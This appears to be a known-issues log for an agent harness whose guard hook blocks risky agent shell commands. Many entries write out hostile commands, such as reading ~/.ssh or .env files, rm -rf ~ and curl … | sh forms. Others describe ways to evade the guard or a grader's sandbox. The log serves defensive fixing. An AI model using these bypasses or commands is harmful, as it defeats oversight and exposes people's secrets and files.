- [x] 2026-12-26 — Found in the merge of v0.9.2: `find ~/.hermes -type f -exec cp {} /tmp \;` passed, and so did
  `find ~/.ssh -type f -exec cat {} +` in every client since v0.8.0. Fixed: a `find` that hands its files to a
  reader (`-exec`, `-execdir`, `-ok`, `-okdir`) counts as a read of each secret file its tests can match
  (`scripts/test-guard.py`). A broad `find` from a folder above, such as `find . -type f -exec grep -l x {} +`,
  passes and can reach a `.env` file there.

- [ ] 2026-12-26 — Found while testing that fix: `find . -name .env -print` is blocked although it prints only
  names, because the guard takes the `.` for the shell command that reads a script. `find src -name .env -print`
  passes. v0.8.0 to v0.9.2 do the same. Fix direction: drop that reading when a `find` stands in front, and
  first cover `find . -name .env | xargs cat`, which is blocked only by this.

- [ ] 2026-12-25 — Known limits of the OpenClaw and Hermes support (experimental): both tools run every
  call when the guard plugin is not loaded, and doctor reads files, so it cannot see that; `update` and
  `status` do not cover the assistants; one OpenClaw workspace is managed at a time; only macOS was
  tried with the real tools. Fix direction: have the plugin write a "loaded" note that doctor can read,
  and add the assistants to the update plan.

- [x] 2026-12-23 — Found in the review of packs: `install --without-pack` leaves the empty
  `.agents/`, `.agents/skills/` and `.claude/skills/` folders that the pack install created. Fixed:
  a pack install records the skill folders it created (`pack_folders` in the install state), and
  removal deletes each of them once it is empty. A folder that existed before the pack install is
  not recorded, so it stays (`scripts/test-packs.py`).

- [ ] 2026-12-24 — Found while making the runtime copy hold the bundled skills and profiles: no
  install or update deletes a runtime file that a later release no longer ships. Once a release
  removes or renames a bundled skill or profile, the old copy stays in `.agentsmith/bundled/`, and
  the runtime then offers it as built in (for example `install --with-skills` from the runtime
  copy installs it again). Code helpers have the same gap, but they are not offered to the person.
  Fix direction: delete a runtime file that the record lists with an unchanged hash and the new
  release does not ship, and plan that deletion in `update plan`.

- [ ] 2026-12-23 — Found in review of the data scenarios: on Linux and Windows, the
  `schema-drift-feed` grader reruns the agent's `import_orders.py` with no write sandbox, so the
  import can write anywhere the operator can. A grandchild process that starts its own session
  also escapes the process-group kill and keeps running after the grader ends. On macOS the rerun
  runs under `sandbox-exec` with writes allowed only in its temporary folder and no reads in the
  operator's home, but a child that calls `setsid()` also lingers there after the group kill; it
  stays inside the sandbox while it runs. Fix direction: wrap the rerun in a Linux namespace or
  bubblewrap sandbox, and on Windows run it in a job object that is closed when the rerun ends; on
  macOS, find and end the processes the import started, by process tree, after the rerun.

- [x] 2026-12-23 — Found while merging the guard fixes (PR #117): each push to a branch with an open
  pull request starts the `verify` workflow twice, once for `push` and once for `pull_request`, and
  both runs need a macOS runner. When GitHub's macOS arm64 runners were short, the second run's
  macOS job was cancelled four times ("not acquired by Runner ... capacity constraints") while the
  first run passed on the same commit, and the failed duplicate blocked the merge for days. Fix
  direction: run `verify` on `push` only for `master` and tags, so a pull request starts one run.
  Fixed: `verify` runs on `push` only for `master`; a pull request gets its one run from
  `pull_request`. A branch without a pull request no longer gets a CI run. Tags never ran `verify`
  (`standalone builds` checks them).

- [x] 2026-12-17 — Found in a review of packs and reproduced by real install and remove runs:
  four ways a pack took or deleted what was the person's. Removing a pack installed for Codex
  alone deleted a server of the same name from the person's `.mcp.json`; two packs in one install
  could declare the same connector, and the second replaced the first; installing again replaced
  an edited `.claude/skills` copy; and removal deleted a `.git` folder made inside a pack folder,
  because the snapshot skips `.git`. Fixed: each pack record lists the servers it wrote to
  `.mcp.json` and only those are replaced or removed there; a name used by two packs of one install
  is refused; the `.claude/skills` copy has the same recorded-hash check as `.agents/skills`; and a
  pack folder holding `.git` is kept with a warning. Packs were not yet in a release.
- [ ] 2026-12-17 — Found in a review of packs: two checks look at a path and then open it by name,
  so a program that swaps the path in between wins. (1) Reading a pack source, `snapshot` refuses a
  link after `lstat`, but `open` follows one, so a file swapped for a link at that moment is read
  from wherever the link points. (2) On removal, `_backup_bytes` refuses a linked backup and then
  reads it by name, so a backup swapped in that moment is restored. Both need a local program that
  already writes in the project or pack folder. Fix direction: open with `O_NOFOLLOW` and check the
  open file with `fstat`; record the backup's hash and compare the bytes read with it.
- [ ] 2026-12-17 — Found while fixing pack removal for CRLF files, by reading `atomic_write` and
  checking in Python: `atomic_write` decides whether a file uses CRLF with `Path.read_text`, which
  turns every `\r\n` into `\n` while reading, so the check never sees CRLF. Every installer write
  through it (instruction files, Claude settings, Codex TOML, verify.conf) turns a CRLF file into
  LF, although its comment says it keeps CRLF files CRLF. Pack writes no longer go through it for
  CRLF files. Fix direction: test the raw bytes (`b"\r\n" in path.read_bytes()`) and run the full
  suite on Windows, where checkouts are often CRLF.
- [ ] 2026-12-17 — Found in a review of packs: before the fix, `install --pack` audits its
  connectors as an `.mcp.json` file, and those installs passed. The audit's `package-unpinned` check knows only `npx` and `uvx`. An MCP configuration that runs
  `pnpm dlx`, `bunx`, `npm exec`, `yarn dlx` or `pipx run` without a version, or that runs
  `python3 -c` code inline, passes `agentsmith audit`. `install --pack` now refuses all of these
  in pack connectors itself (`packs.check_launch`). Fix direction: share that check with
  `artifact_audit.check_command` and the config audit.
- [ ] 2026-12-23 — Found in a review of the evaluation skill arm: Claude trials keep the
  operator's real HOME, so an arm without a skill is free of other skills only if
  `--setting-sources project` keeps Claude Code from loading `~/.claude/skills`. The trial's
  sandbox settings deny reads under the home folder, but whether skills from there are listed to
  the model has not been checked in a live run. Codex trials already run with an isolated HOME.
  Fix direction: give Claude trials of a skill experiment an isolated HOME as well.
- [x] 2026-12-16 — Found in a check of the guard before its first release: `outside-write` read only
  redirections, so `rm -rf ~`, `rm -rf /`, `cp a ~/f`, `mv a /opt/f` and `find ~ -delete` were
  allowed, while `hooks/README.md` said the rule covered shell writes outside the project. Fixed: the
  path operands of the common file-changing commands count as writes (the list is in
  `hooks/README.md`). A path the check cannot resolve is blocked. A `cd` or `pushd` earlier in the
  same command is followed, and `xargs` feeding one of these commands is blocked. Still open:
  writes by other programs (`git clone DIR`, `tar -x -C DIR`, `parallel`, interpreters) are not
  checked. The guard was not yet in a release.
- [x] 2026-12-16 — Found in a review of the guard runtime move: the guard's event log stays in
  `<project>/.agentsmith/logs/`, and the log file was opened with `O_NOFOLLOW`, which checks only the
  last name. An agent that turned `logs/` or `.agentsmith/` into a symbolic link could make the
  unsandboxed hook create `guard-events.jsonl` wherever the link pointed. Fixed: the guard writes no
  log line when either folder is a link; the decision is unchanged. A link higher up the path is
  still followed. The guard was not yet in a release.
- [x] 2026-12-17 — Found when a full `agentsmith verify` ran while a second one ran in another
  worktree: the autonomous-run check "stopped run no longer reserves its former scope" failed once.
  The waiting run had not failed; its error output held only the normal sandbox warning. The test
  gave a new run about 2.5 seconds to become active (50 checks, 0.05 s apart), and under that load
  the start took longer. Two reruns of the phase alone passed (243 of 243). Fixed: the wait is about
  10 seconds. A timing failure has no test that fails on demand, so this fix has none.
- [ ] 2026-12-17 — Found by tracing the false blocks of a measured guard evaluation run: Codex
  ran `source .env` before a test in `api-key-stays-untracked`, and the guard denied it as
  secret-exposure (the 3 Codex secret-exposure denials in that scenario; the causes found for the
  other false blocks are fixed). The test
  only needed the variables, not their values in the output. The denial stays on purpose: after
  `source .env` every secret is in the shell, and any later command can print it. Open question:
  whether a narrow form such as `set -a; . .env; set +a` followed only by a test command can be
  allowed without opening that path.
- [x] 2026-12-16 — Found by tracing the false blocks of a measured guard evaluation run:
  `grep -rn sk-test --exclude=.env .` was denied as secret-exposure, because the value after `=` was
  read as a file name. Fixed: for grep, rg, ag and ack, the values of `--exclude` and
  `--exclude-dir`, and a `-g`, `--glob` or `--iglob` negated with `!` (with `=` or as the next word),
  are globs that name no file read. A selecting glob (`--include=.env`, `rg -g .env`) names the files
  read and still counts; a review caught a first version that skipped it. `--exclude-from` still
  counts as a read. Found at the same time and fixed: the file named by
  `grep -f` (or awk and sed `-f`) was skipped as a pattern, so `grep -f .env x` was allowed; it now
  counts as a read. The guard was not yet in a release.
- [x] 2026-12-16 — Found by tracing the false blocks of a measured guard evaluation run: when one
  command read its program from standard input (`python3 - <<'EOF' ... EOF`), the guard treated
  every word of every command in the text as program text, including commands after `;`, `&&`,
  `||` or a newline. `./.agentsmith/agentsmith verify` after such a here-document was denied as
  guard-integrity. Fixed: only the here-documents and here-strings of the interpreter's pipeline,
  and the words of the commands in that pipeline, count as program text. A protected path written
  inside the interpreter's here-document is still denied. A review caught that a `( )` or `{ }`
  group piped into the interpreter lost its earlier commands; every command of such a group now
  counts. Still not caught, as a documented static limit: a script written to a file and then fed
  to the interpreter (`echo ... > /tmp/x.py; python3 - < /tmp/x.py`), which the earlier reading
  denied only because it took the whole text as program text. The guard was not yet in a release.
- [x] 2026-12-16 — Found in review and reproduced: the guard's shell parser did not read comments, so
  a quote inside one opened a string that hid the next line. `true # don't` followed by a line
  `git reset --hard # it's` was allowed, while `git reset --hard` alone was denied. Fixed: a `#`
  that starts a word begins a comment to the end of the line, as in bash, and a `#` inside a word
  (`a#b`, a URL fragment) stays a plain character. The PowerShell and cmd reading also removes
  `<# #>` blocks and `REM` and `::` lines, and the script of `cmd /c` keeps `#` as a plain character.
  A review of that fix found that a `#` after an escaped blank or operator (`echo a\ #; git reset
  --hard`) was read as a comment, which bash does not do; fixed before release as well.
  The guard was not yet in a release.
- [x] 2026-12-16 — Found by research into where hooks run, and reproduced: Claude Code and Codex run
  command hooks outside their OS sandbox with the person's full rights, and every guard hook ran
  `<project>/.agentsmith/guard.py`. The sandbox lets the agent write the project, and the guard's
  shell analysis can be evaded (a script written to disk and then run), so an evaded write to
  `guard.py` or `guard_core.py` would have run on the next tool call outside the sandbox. A test
  that replaced both files in the project with code that allows everything saw the hook exit 0 for
  `git reset --hard`; the real Codex 0.178.0 macOS sandbox (`codex sandbox -P :workspace`) allowed
  the write to the project copy. A virtual environment as the hook's Python had the same problem: a
  `.pth` file in its site-packages runs on every hook, even under `-I`. Fixed: hooks run a copy in
  `~/.agentsmith/guard/<digest>/`, outside both clients' default write roots, with the base Python
  the installing one resolves to, never one in a virtual environment, the temporary folder or the
  project (a review found the first version checked only the project); doctor reports a copy whose bytes changed
  (`guard-runtime-altered`) and hooks that still run the project copy (`guard-runtime-in-project`).
  Hooks installed before the fix keep the old path until the person runs `install --with-guard`.
- [ ] 2026-12-16 — Found in a review of the config audit fix: the audit's command recognizer
  (`config_audit._shell_commands`, which the artifact audit shares) reads only simple commands
  joined by `;`, `&`, `|` and newlines, and `sh -c`, `env` and assignment prefixes. It gives no
  finding for a download that runs inside `$(curl …)`, backticks or `<(curl …)`, in a subshell
  `(curl …) | sh` or a group `{ curl …; } | sh`, behind a wrapper (`curl … | sudo sh`,
  `time curl … | sh`), or inside `if …; then curl … | sh; fi`. Each was checked to return no
  finding. Static reading of these forms is out of scope for this audit, which is advisory. Fix
  direction: follow the guard's handling of substitutions, wrappers and reserved words.
- [ ] 2026-12-16 — Found while fixing the config audit's lexing cost (entry of 2026-12-11 below), by
  timing `guard_core.parse_shell`: the guard lexes shell text with `shlex` too, and one long token
  costs quadratic time there as well: 0.10 s for 100,000 characters and 0.32 s for 200,000 on a Mac.
  The guard reads payloads up to 1 MiB, so one tool call with a single near-1 MiB word would hold the
  hook for several seconds before it answers (about 8 s by the same curve). Not yet tried through a
  client, so what a client does when the hook runs that long is not checked. Fix direction: the linear lexer in `config_audit._split_words`, with
  the guard's here-document, backtick and redirection handling kept.
- [x] 2026-12-14 — Found by reading `evaluate.py` while adding the guard as an evaluation arm; not
  reproduced, since no standalone build was at hand: a live `agentsmith evaluate` from the
  standalone build cannot work. The runner starts Python as `sys.executable`, which in that build
  is the `agentsmith` program itself: each trial's install (`sys.executable agentsmith.py install`),
  the secret scan of each record, the `{python}` placeholder of a hooks file and the `--hooks
  guard` hook command all use it. Dry runs and `--compare` do not start Python. Workaround: run
  live evaluations from a checkout. Fix direction: find a Python on PATH for these calls, as
  `install --with-guard` does in the standalone build, or refuse `--live` there with that advice.
  Fixed on 2026-12-26: `--live` is refused there, before any paid call, with that advice.
- [ ] 2026-12-16 — Found while building pack removal, by reading `uninstall` and then reproduced
  in a temporary project: after `install --with-mcp context7` and `install --uninstall`, a person's
  own `.mcp.json` keeps its servers but comes back reformatted (indented, with a final line break),
  because uninstall rewrites the file after taking the bundled servers out. Pack connectors already
  restore the file byte for byte from the backup when nothing else changed it. Fix direction: record
  before and after hashes for the bundled MCP write too, as the guard and packs do.
- [x] 2026-12-13 — Found in a review of the guard installer, by reading `guard.py`: guard-integrity
  protected the hook files in a `CODEX_HOME` or `FREEHAND_HOME` with another folder name only when the
  hook's own environment held those variables. A client that started the hook without them left
  `config.toml`, which can switch Codex hooks off, and the FreeHand `config.json` open to an agent's
  write. Fixed: the policy takes an optional `protected_paths` list, and a new install writes the
  Codex `hooks.json` and `config.toml` and the FreeHand `config.json` it resolved into it. A policy
  an earlier build wrote keeps its bytes, since a re-pin never edits the policy, so it still relies on
  the environment until the person adds the paths or removes and reinstalls the guard.
- [x] 2026-12-13 — Found in a review of the guard installer, and reproduced in a temporary home with a
  guard that had just logged two decisions: once the installation was 30 days old, `doctor` warned
  `hook-unused-30-days` for `guard` and advised removing it. The unused-hook check counts only
  `hook-events.jsonl`, and the guard logs to `guard-events.jsonl`. Fixed: the guard is left out of
  that check; doctor's guard row already says whether it is active.
- [ ] 2026-12-13 — Found while testing the doctor fix above: doctor's hook check reads
  `~/.claude/settings.json` and the project's `.claude/settings.json`, not
  `.claude/settings.local.json`. AgentSmith's own project hooks are not written there except the
  guard, which doctor checks on its own row, so nothing is misreported today. A hook a person moves
  into the local file is not listed. Fix direction: read the local file too.
- [x] 2026-12-13 — Found in a review of the guard installer, by reading `guard_install.py`: the module
  docstring said evaluation runs write "the same policy" as an install, but `guard_hook_events`
  leaves out the temporary folder on purpose (trials run there, so allowing it would allow the
  outside-write target too), and nothing in its result said so. It also accepted an empty or
  relative `allow_roots` and wrote the policy in place, through a link at that name if one was
  there. Fixed: the docstring says what differs; the returned mapping carries a `policy` note with
  the path, hash, allowed folders and whether the temporary folder is allowed, for a head-to-head
  report; `allow_roots` must be non-empty and absolute; the policy is written to a temporary file
  and renamed into place, and a link at the policy's name is refused.
- [ ] 2026-12-13 — Found while checking how other project hooks are written, during the guard fix:
  `--with-memory-startup` writes its SessionStart hook into the project's `.claude/settings.json`
  and `.codex/hooks.json` with the absolute paths of this machine's Python and AgentSmith runtime.
  Teams often commit `.claude/settings.json`, so a clone, a moved folder or another machine gets a
  hook that cannot start. A SessionStart hook failure does not block the session, so the effect is an
  error at each start, not a lockout. `--with-hooks` is not affected: its pre-commit hook lives in
  `.git/hooks`, which Git never commits. Fix direction: write the Claude hook to
  `.claude/settings.local.json`, as the guard now does.
- [ ] 2026-12-13 — Found in a review of the guard installer: a project's Codex guard hook stays in
  `.codex/hooks.json` with the absolute paths of this machine. Codex reads project hooks only from
  the trusted project's `.codex/` folder and has no per-person project file (Codex hooks and config
  reference, read 2026-12-13). If that file is committed, a clone or moved folder gets a hook that
  cannot start, and Codex may run the tool when a hook fails (doctor says so). Codex's hooks page
  says a linked Git worktree can read hooks from the main checkout; that hook uses the main
  checkout's policy, which allows only the main checkout, so writes in the worktree count as
  outside-write. The install now names the file when Git would commit it. Fix direction: none
  inside the project while Codex has no local hooks file; a user-wide guard avoids it.
- [x] 2026-12-13 — Found in a review of the guard installer, and reproduced with a committed project
  and a linked worktree: the project's Claude guard went into `.claude/settings.json`, the settings
  file teams commit, with absolute paths for this machine and `"onFailure": "block"`. In a moved
  or cloned checkout every Claude tool call was blocked, because Python could not open the old
  `guard.py`. In a worktree the hook used the main checkout's policy, which allows only the main
  checkout and the temporary folder. Fixed: the project guard goes into
  `.claude/settings.local.json`, the per-person file; a guard hook found in `.claude/settings.json`
  moves out of it on the next `--with-guard` (byte for byte when that file did not change) and is
  removed by uninstall; the install names a hook file that Git would commit.
- [x] 2026-12-13 — Found in a review of the guard installer, and reproduced in a temporary home: the
  commands that the guard's fail-closed message and `hooks/README.md` give for a user-wide guard
  acted on Claude only. A `--global` run with no `--profile` took the full install path, where a
  missing `--agent` means `claude`. After a guard install for Claude, Codex and FreeHand,
  `install --global --without-guard` left the Codex and FreeHand guards and the policy in place,
  recorded the guard as off, ran a native Claude install and cut the record's agents down to
  `claude`, after which `--uninstall --global --agent freehand` refused to touch FreeHand. With a
  FreeHand-only guard and an edited policy, `install --with-guard --global` added a Claude guard and
  left every FreeHand shell call blocked on the old hash. `--uninstall` without `--agent` also left
  the Codex and FreeHand guards. Fixed: a global guard-only change takes the same path as a project
  one (recorded agents, record unchanged, no native install); a re-pin rewrites every guard hook that
  uses the policy; without `--agent`, `--without-guard` and uninstall remove the guard from every
  client in the scope; the guard stays recorded while one of its hooks remains. A guard-only change
  that names with `--agent` a client the record does not list now stops with exit 2 and names the
  install command that adds it, because a guard the record does not know is one that uninstall and
  update never see.
- [ ] 2026-12-13 — Found while fixing the guard's interpreter check, and reproduced with a
  `python3.14t` link to Python: `managed_hook_name` in `agentsmith.py` still knows AgentSmith's own
  hooks (memory-startup, handoff and the DESIGN.md reminder) by an interpreter name that matches
  `python`, `python3` or `python3.13`. Steps: run `install --agent claude --profile software-dev
  --with-memory-startup` twice with that interpreter; `.claude/settings.json` then holds two
  SessionStart hooks, and `--uninstall` leaves both. Fix direction: recognise these hooks by the
  `agentsmith.py hook <name>` words, as the guard now does with its own script.
- [x] 2026-12-13 — Found in a review of the guard installer, and reproduced with a `python3.14t` link
  to Python: the installer knew a guard hook only when the interpreter's file name matched
  `python*` or `py`. With a free-threaded build or PyPy, a re-run added a second guard hook, and
  uninstall deleted the policy but left both hooks, so every tool call failed closed with
  `policy-missing`. Fixed: a guard hook is known by its `.agentsmith/guard.py` script whatever the
  interpreter, and the installer refuses to write a hook command that it cannot read back.
- [x] 2026-12-13 — Found in a review of the guard installer: no test covered a re-pin over a
  settings file that existed before the guard. With the re-pin branch of `guard_install.install`
  removed, every guard install test still passed, yet `--without-guard` then rewrote the person's
  file in AgentSmith's format instead of restoring its earlier bytes. Fixed: a test re-pins over a
  pre-existing `.codex/hooks.json` and checks the byte-exact restore, and a mutant checks the test.
- [x] 2026-12-11 — Found while wiring the guard into uninstall, and reproduced on v0.7.1 (`cc44459`):
  a project uninstall removes every AgentSmith hook from the user's `~/.claude/settings.json` and
  `$CODEX_HOME/hooks.json`, including hooks that a `--global` install registered and that point at
  `~/.agentsmith/`. Steps: `install --global --agent claude --with-handoff-hooks`, then install and
  uninstall any project with `--agent claude`; the user-wide handoff hook is gone. A user-wide guard
  is now kept (`keep=("guard",)`), but the other hooks are not. Fixed: a project uninstall removes a
  user-wide hook only when its command runs this project's `.agentsmith/agentsmith.py`. A hook that
  runs the standalone binary names no project, so it stays when a global install records user-wide
  hooks. Tests in `scripts/test-installer-safety.py` cover Claude and Codex.
- [x] 2026-12-11 — Found while writing the guard's install tests: the guard's fail-closed message told
  the person to run `agentsmith install` to repair it, but a plain re-install does not re-pin an
  edited policy, so the call kept failing. Fixed: the message names `agentsmith install --with-guard`
  (with `--global` for a user-wide guard), and a test runs the named command and checks that the
  hook allows calls again.
- [x] 2026-12-14 — Found while fixing the Windows secret-scan failure above: 19 calls in
  `agentsmith.py` run a child process in text mode without an `encoding`, so on Windows they decode
  its output in the code page (often cp1252). Four of them read a path from git:
  `source_release_identity` (`rev-parse --show-toplevel`), `validate_post_update_health`
  (`rev-parse --git-path hooks`), `git_value` and the memory helper's `read`. A folder name with a
  "ü" or another non-ASCII letter would come back garbled, as it did for secret-scan. Not yet
  reproduced for these calls. Fix direction: read git output as UTF-8 with `errors="replace"`, and
  extend the test that already checks `evaluate.py` for this to `agentsmith.py`. Reproduced on a Mac
  with the Windows default simulated (cp1252): in a repository whose folder and branch hold a "ü",
  `source_release_identity` found no commit, and `memory_git_identity` and the handoff note gave the
  branch as "feature-Ã¼". Fixed: all 19 calls read UTF-8 with `errors="replace"`, and the three that
  start AgentSmith itself (the staged install and doctor of `update apply`, and the startup recall
  hook) also set `PYTHONIOENCODING=utf-8`, so the child writes what the parent reads.
  `scripts/test-subprocess-encoding.py` fails on any text-mode call in `agentsmith.py` that names no
  encoding, and repeats the three reproductions.
- [x] 2026-12-13 — Found by the Windows CI runner on the pull request for the evaluation runner 7:
  in a project installed by the test and made a Git repository with `git init` and `git add`, the
  verify phase `.agentsmith\agentsmith.cmd secret-scan --all` stopped with "needs a Git
  repository". The same test passes on Linux and macOS. The folder name holds a "ü". Fixed:
  `secret_scan_root` reads git's path as UTF-8 (the Windows default, cp1252, garbled the folder
  name), and the message includes git's own reason. The test passed on both Windows runs that
  followed, so the decoding was the cause.
- [x] 2026-12-13 — Found by the Windows CI runner on the pull request for the evaluation runner 7:
  two evaluation tests read the output of `agentsmith evaluate` as UTF-8, but the child process
  wrote it in the Windows default, cp1252. A "ü" in the output (byte 0xfc) stopped the reader
  thread, the output came back empty, and the assertion message itself raised a TypeError.
  Forcing cp1252 on a Mac gives the same failure. Fixed: every `agentsmith evaluate` child in these
  tests runs with `PYTHONIOENCODING=utf-8` and is read as UTF-8.
- [x] 2026-12-13 — Found by CI on the pull request for the evaluation runner 7: the test
  that keeps the committed head-to-head records comparable failed on Linux, macOS and Windows
  runners and passed on the Mac that made the records. A scenario prompt names the Python
  interpreter that runs it, the records keep only the prompt's SHA-256, and the test rebuilt
  each prompt with the interpreter running the test. Fixed: the test rebuilds the prompts with
  the interpreter path of the recorded runs. It passes from any interpreter path and still fails
  when a scenario's wording changes.
- [x] 2026-12-11 — Found by a stub-client run of the guardrail suite from a project's installed
  runtime (`.agentsmith/agentsmith.py evaluate --live`): every trial stops with "No such profile
  'software-dev'". Each trial installs AgentSmith into its temporary repository with the profile,
  and the runtime copy ships without `profiles/`, as in the 2026-12-03 entry below. Dry runs and
  `--compare` work from the runtime copy. Workaround: run live evaluations from a release checkout.
  Fix direction: the same as that entry, or let the trial install take the profile from the
  checkout that the runtime was installed from. 2026-12-23, found in a review of the evaluation
  skill arm: the runtime copy also has no `skills/`, so `evaluate --skill NAME` and
  `install --with-skills` from an installed runtime cannot find bundled skills; `--skill` says
  so and asks for a skill folder path. Fixed: the runtime copy now holds the core rules,
  the built-in profiles and the bundled skills in `.agentsmith/bundled/` (about 200 KB). They do not
  go in `.agentsmith/profiles/`, because that folder holds the project's own profiles. The runtime
  also holds the verify presets, the templates and the status line helper. Every file is listed in
  the install record, so doctor checks it and an update replaces it. From the runtime copy,
  `install --assemble-only --profile software-dev` writes the same rules as a checkout, and
  `install --with-skills` installs the bundled skills (`scripts/test-installer-safety.py`).
- [x] 2026-12-10 — Found by checking every path in `config/verify-presets/*.conf` against the
  repository and `scaffold_project`: the `software-dev`, `devops-setup` and `security-audit`
  presets suggest `secrets :: ./scripts/secret-scan.sh --all`, but an install never creates
  `scripts/secret-scan.sh` in a project. Only this repository has it. In a throwaway project
  installed with those profiles and `--with-hooks`, the uncommented phase failed with
  `./scripts/secret-scan.sh: No such file or directory` (exit 127), and
  `./.agentsmith/agentsmith secret-scan --all` passed. The other missing paths are the project's
  own: six say "(write this)" (`scripts/loop-state-check.sh`, `scripts/loop-budget-check.sh`,
  `scripts/check-citations.sh`, `scripts/smoke.sh`, `scripts/check-exposed-ports.sh`,
  `scripts/repro-findings.sh`), while `data-crunching` names `scripts/validate_schema.py`,
  `scripts/reconcile_row_counts.py` and `pipeline.py` without that note. Fix direction: point the
  `secrets` lines at the installed runtime (its launcher name differs on Windows), and mark the
  `data-crunching` examples as the project's own. Fixed: the presets call the installed launcher,
  and install writes the form the platform can run (`.agentsmith\agentsmith.cmd` on Windows,
  `agentsmith` on PATH for a standalone install). `data-crunching` runs one line per `agentsmith
  check` kind, and a line that names the project's own script says "(write this)". A test fails
  any preset line that names a script no install creates without that mark.
- [x] 2026-12-10 — Found while changing the README category to "the open-source agent harness":
  `docs/08-how-to-add-a-profile.md` said "none of the eight profiles fits well, write a ninth",
  but ten profiles ship (nine primary profiles and the `autonomous-loops` modifier). Fixed: the
  sentence no longer names a count, so it cannot go stale again.
- [x] 2026-12-10 — Found while building the tool-call guard: the advisory config audit
  (`config_audit._shell_commands`) misses a download-and-execute or an unpinned launcher that
  follows a newline or a `#` inside a word. `shlex` treats a newline as plain whitespace, so
  `true` + newline + `curl … | bash` reads as one command named `true`; and `shlex` starts a comment
  at any `#`, so `echo a#b; curl … | bash` loses everything after the `#`. Both return no finding
  today; `curl … | bash` alone is found. Fix direction: the guard's recognizer in `guard_core.py`
  (newline as a separator, no comment stripping), or share it once the guard ships. Fixed in
  `config_audit.py`: a newline separates commands, and `#` starts a comment only at the start of a
  word, as in bash. A first version read every `#` as a plain character, as the guard does; a
  review showed that an apostrophe inside a real comment (`true; # don't` + newline +
  `curl … | sh`) then opened a quote that hid the download, and that `echo done # don't remove`
  made the file unreadable. The audit does not call `guard_core.parse_shell`: that also lexes with `shlex` (see
  the next entry), and it lists the shell after `sh -c` as a command of its own, which would make
  the audit's "download, then a shell" rule flag `bash -c "curl -o file URL"`. A quoted or
  escaped `;`, `&` or `|` is now read as text, as the shell reads it, where `shlex` made it a
  separator.
- [x] 2026-12-10 — Found while adding the guard's mutants: `scripts/test-guard-mutations.py` copied
  only tracked files, so a new guard and its tests could not be swept before their first commit
  (the mutant's file was missing from the copy). Fixed: the sweep copies what `git add -A` would
  stage, tracked files plus untracked files Git does not ignore.
- [x] 2026-12-11 — Found while timing the artifact audit on hostile input: the shared command
  recognizer in `config_audit.py` lexes with `shlex`, which grows each token one character at a
  time. One long token costs quadratic time: 0.11 s for 100,000 characters, 0.36 s for 200,000 and
  1.40 s for 400,000 on a Mac. A hook command near the 1 MiB read limit would hold `audit-config` for
  about ten seconds. `artifact_audit.py` avoids it by lexing only lines under 16 KiB that name a
  download tool or a package launcher. Fix direction: apply the same bound in `config_audit.py`.
  Fixed: `config_audit.py` no longer uses `shlex`. A small lexer joins each word from regular
  expression matches once, so the cost is linear: a 200,000-character token, a 200,000-character
  `bash -c` script and 50,000 quoted pieces in one word each take well under 0.25 s, which a test
  checks.
- [x] 2026-12-11 — Found by the new artifact audit on the bundled skills: the `new-research`
  description named `docs/research/<slug>.md`. The Agent Skills rules forbid XML tags in a
  description, and the skill packaging check refuses any `<` or `>`. Fixed: the description now
  says it scaffolds a note in `docs/research/`. A test now audits every bundled skill.
- [ ] 2026-12-11 — Found by `agentsmith verify` on a Mac where other verify runs were going at the
  same time: `scripts/test-agent-conformance.py` failed once with "explicit-target self-update
  reassembles only that project and preserves its identity: Git fixture setup failed". The run
  before it and a rerun of the phase passed with the same code. That message covers three causes (a
  Git fixture step failed, the first `--assemble-only` install failed, or the probe commit or push
  failed), and the test keeps none of their output, so the cause is unknown. Fix direction: name
  the step that failed and keep its stderr in the message.
- [x] 2026-12-03 — Found while updating a real Mac to v0.7.0: `agentsmith install` run from the
  installed runtime (`~/.agentsmith/agentsmith.py`, behind `~/.local/bin/agentsmith`) crashes with
  `FileNotFoundError: .../.agentsmith/config/statusline.py`, because the runtime copy ships without
  `config/`. Profile changes from that runtime already fail for the same reason (no `profiles/`).
  `update plan` and `update apply` work. Workaround: run `install` and `profiles switch` from a
  release checkout, as `docs/23` does. Fix direction: ship `config/` with the runtime, or refuse
  `install` from an installed runtime with a message that names the checkout route. Fixed with the
  2026-12-11 runtime-copy entry above: the runtime ships the data an install reads, and
  `install --global`, a project install and `profiles switch` run from the runtime copy.
- [x] 2026-12-03 — Found by the rule-tier head-to-head: a fresh install's `.harness/verify.conf` holds
  only commented presets and an unwired placeholder phase that exits 1, and the lean rules tell the
  agent to run `agentsmith verify` before calling work done. In several trials the agent ran it,
  saw it fail and reported a failing check or spent steps on it. Fixed: while the placeholder is
  the only phase, `verify` does not run it and stops with "not configured" (exit 2), which says
  this is a setup gap, not a failing check, and names the discovery commands; `--record` writes no
  receipt. A project install ends by saying verification is not configured and by showing what
  `verify discover` proposes, without applying it. `scripts/test-verify-receipts.py` and
  `scripts/test-installer-safety.py` failed before the fix.
- [x] 2026-12-03 — Found by Windows CI on #100: five subprocess calls in `evaluate.py` used text
  mode without an encoding, so on Windows they decoded as cp1252. The new API-key grader reads
  `git log -p` over the installed rules, which hold UTF-8 characters; the reader thread died and
  `stdout` came back as `None`. The same applied to client output since 2026-08-27. Fixed: every
  text-mode subprocess in `evaluate.py` decodes UTF-8 with replacement, and a test fails if one
  names no encoding.
- [x] 2026-12-03 — Found by divya0795 while preparing #84: the staged secret scan (the pre-commit
  mode) missed a secret that followed a form feed inside an added line. `str.splitlines()` also
  breaks at form feeds, vertical tabs, the file and group separators and Unicode line separators,
  and the text after one lost its leading `+`, so it was never scanned. Reproducing it showed that
  a lone carriage return did the same through universal-newline decoding. Scanning the file
  directly caught both. Fixed: the staged diff is decoded from bytes and split on `\n` only;
  `scripts/test-secret-scan.py` covers six separators and failed before the fix.
- [x] 2026-12-04 — Claude roles in autonomous runs no longer meet the Bash denials described in the
  next entry. Every Claude role gets a `Bash` allow rule, and `prepare` and `start` print a warning
  naming the Claude roles before the run starts. The sandbox still decides what a command may do
  (`allowUnsandboxedCommands: false`). Live probes with Claude Code 2.1.336 on 2026-12-04: with the
  rule, a maker ran a loop with a pipe, its write outside the allowed folders failed with "operation
  not permitted", and `curl` could not reach the network (exit 56); a read-only checker ran a
  compound command and its write to the worktree failed. Without the rule, the same loop was a
  permission denial. `scripts/test-autonomous-state.py` failed before the change.
- [ ] 2026-12-02 — Found by the second head-to-head run: under `--permission-mode dontAsk`, Claude
  Code 2.1.334 often denies sandboxed Bash commands that contain shell variables, heredocs, pipes or
  loops (`python3 verify.py; echo "exit=$?"`, `for f in $(git ls-files)`). In the head-to-head suite,
  29 of 60 Claude trials had at least one denial, and all 4 failed trials stopped on one; in the
  foundation suite, both verification scenarios failed in both arms on it. Autonomous-run roles are
